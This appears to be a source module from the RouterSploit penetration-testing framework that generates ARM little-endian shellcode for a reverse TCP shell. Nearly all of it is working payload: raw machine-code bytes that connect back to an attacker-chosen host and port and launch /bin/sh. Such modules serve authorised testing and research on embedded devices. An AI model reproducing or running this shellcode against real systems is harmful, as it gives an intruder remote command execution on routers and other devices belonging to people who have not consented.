from routersploit.core.exploit import *
from routersploit.core.exploit.payloads import (
    ArchitectureSpecificPayload,
    Architectures,
    ReverseTCPPayloadMixin,
)


class Payload(ReverseTCPPayloadMixin, ArchitectureSpecificPayload):
    __info__ = {
        "name": "ARMLE Reverse TCP",
        "description": "Creates interactive tcp reverse shell for ARMLE architecture.",
        "authors": (
            "Marcin Bury <marcin[at]threat9.com>",  # routersploit module
        ),
    }

    architecture = Architectures.ARMLE

    def generate(self):
        reverse_ip = utils.convert_ip(self.lhost)
        reverse_port = utils.convert_port(self.lport)

        return (
            b"\x01\x10\x8f\xe2"
            + b"\x11\xff\x2f\xe1"
            + b"\x02\x20\x01\x21"
            + b"\x92\x1a\x0f\x02"
            + b"\x19\x37\x01\xdf"
            + b"\x06\x1c\x08\xa1"
            + b"\x10\x22\x02\x37"
            + b"\x01\xdf\x3f\x27"
            + b"\x02\x21\x30\x1c"
            + b"\x01\xdf\x01\x39"
            + b"\xfb\xd5\x05\xa0"
            + b"\x92\x1a\x05\xb4"
            + b"\x69\x46\x0b\x27"
            + b"\x01\xdf\xc0\x46"
            + b"\x02\x00"
            + reverse_port  # "\x12\x34" struct sockaddr and port
            + reverse_ip  # reverse ip address
            + b"\x2f\x62\x69\x6e"  # /bin
            + b"\x2f\x73\x68\x00"  # /sh\0
        )
